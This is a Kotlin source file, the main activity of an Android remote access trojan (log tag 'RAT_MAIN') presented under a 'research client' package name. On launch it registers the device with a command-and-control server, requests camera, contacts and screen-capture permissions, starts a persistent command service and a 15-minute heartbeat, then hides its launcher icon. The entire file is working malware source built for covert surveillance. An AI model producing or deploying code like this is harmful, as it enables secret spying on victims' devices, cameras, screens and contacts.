package com.security.AndroidResearchClient

import android.Manifest
import android.app.Activity
import android.content.ComponentName
import android.content.Intent
import android.content.pm.PackageManager
import android.media.projection.MediaProjectionManager
import android.os.Bundle
import android.util.Log
import androidx.activity.ComponentActivity
import androidx.activity.result.contract.ActivityResultContracts
import com.security.AndroidResearchClient.client.device.DeviceInfoCollector
import com.security.AndroidResearchClient.client.network.ApiClient
import com.security.AndroidResearchClient.client.screen.MediaProjectionHolder
import com.security.AndroidResearchClient.client.service.CommandService
import org.json.JSONObject
import androidx.work.*
import com.security.AndroidResearchClient.client.worker.HeartbeatWorker
import java.util.concurrent.TimeUnit

class MainActivity : ComponentActivity() {

    private val permissionLauncher = registerForActivityResult(
        ActivityResultContracts.RequestMultiplePermissions()
    ) { permissions ->
        Log.d(TAG, "Permissions result: $permissions")
        // After runtime permissions, request MediaProjection
        requestMediaProjection()
    }

    private val mediaProjectionLauncher = registerForActivityResult(
        ActivityResultContracts.StartActivityForResult()
    ) { result ->
        if (result.resultCode == Activity.RESULT_OK && result.data != null) {
            MediaProjectionHolder.resultCode = result.resultCode
            MediaProjectionHolder.data = result.data
            Log.d(TAG, "MediaProjection permission granted")
        } else {
            Log.d(TAG, "MediaProjection permission denied")
        }
        // Proceed regardless - screenshot just won't work if denied
        startServiceAndHide()
    }

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)

        // Register device with C2 server
        val deviceInfo = DeviceInfoCollector.collect()
        val json = JSONObject(deviceInfo).toString()
        ApiClient.registerDevice(json)
        Log.d(TAG, "Device registered")

        // Start permission flow: CAMERA -> MediaProjection -> start service
        requestPermissions()
    }

    private fun requestPermissions() {
        permissionLauncher.launch(
            arrayOf(
                Manifest.permission.CAMERA,
                Manifest.permission.READ_CONTACTS,
                Manifest.permission.POST_NOTIFICATIONS
            )
        )
    }

    private fun requestMediaProjection() {
        val projectionManager = getSystemService(
            MEDIA_PROJECTION_SERVICE
        ) as MediaProjectionManager
        mediaProjectionLauncher.launch(projectionManager.createScreenCaptureIntent())
    }

    private fun startServiceAndHide() {
        // Start foreground service
        val serviceIntent = Intent(this, CommandService::class.java)
        startForegroundService(serviceIntent)
        Log.d(TAG, "Foreground service started")

        // Enqueue periodic heartbeat as backup (every 15 min)
        val periodicWork = PeriodicWorkRequestBuilder<HeartbeatWorker>(
            15, TimeUnit.MINUTES
        ).build()
        WorkManager.getInstance(this)
            .enqueueUniquePeriodicWork(
                "heartbeat_backup",
                ExistingPeriodicWorkPolicy.KEEP,
                periodicWork
            )

        // Hide launcher icon
        hideAppIcon()

        finish()
    }

    private fun hideAppIcon() {
        val componentName = ComponentName(
            this,
            "com.security.AndroidResearchClient.MainActivityAlias"
        )
        packageManager.setComponentEnabledSetting(
            componentName,
            PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
            PackageManager.DONT_KILL_APP
        )
        Log.d(TAG, "Launcher icon hidden")
    }

    companion object {
        private const val TAG = "RAT_MAIN"
    }
}
